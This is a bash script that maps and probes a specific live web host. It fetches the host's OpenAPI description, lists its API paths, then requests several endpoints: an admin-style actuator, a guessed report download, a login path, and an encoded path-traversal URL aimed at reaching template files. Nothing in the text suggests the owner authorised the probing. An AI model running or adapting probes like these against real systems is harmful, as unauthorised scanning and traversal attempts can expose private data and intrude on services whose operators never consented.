#!/bin/bash
o=out.txt; > $o
curl -skL --max-time 40 -o raven_openapi.json "https://elastic.messangi.me/raven/docs"; echo "raven openapi $(wc -c < raven_openapi.json)" >> $o
python3 - <<'PY' >> $o
import json
try:
    d=json.load(open('raven_openapi.json'))
    print("title",d.get('info',{}).get('title'))
    for p in sorted(d.get('paths',{})):
        print(p, ",".join(sorted(d['paths'][p].keys())))
except Exception as e: print("ERR",e)
PY
for u in "https://elastic.messangi.me/kingslanding/download/" "https://elastic.messangi.me/kingslanding/download/report.csv" "https://elastic.messangi.me/kingslanding/page/index.html" "https://elastic.messangi.me/kingslanding/page/..%2f..%2ftemplates%2findex.html" "https://elastic.messangi.me/kingslanding/i1/login/aaaa" "https://elastic.messangi.me/kingslanding/actuator" ; do
  c=$(curl -sk --max-time 20 -o /tmp/b -w "%{http_code}" "$u"); echo "$u -> $c len=$(wc -c < /tmp/b) :: $(head -c 200 /tmp/b | tr -d '\n')" >> $o
done
cat $o
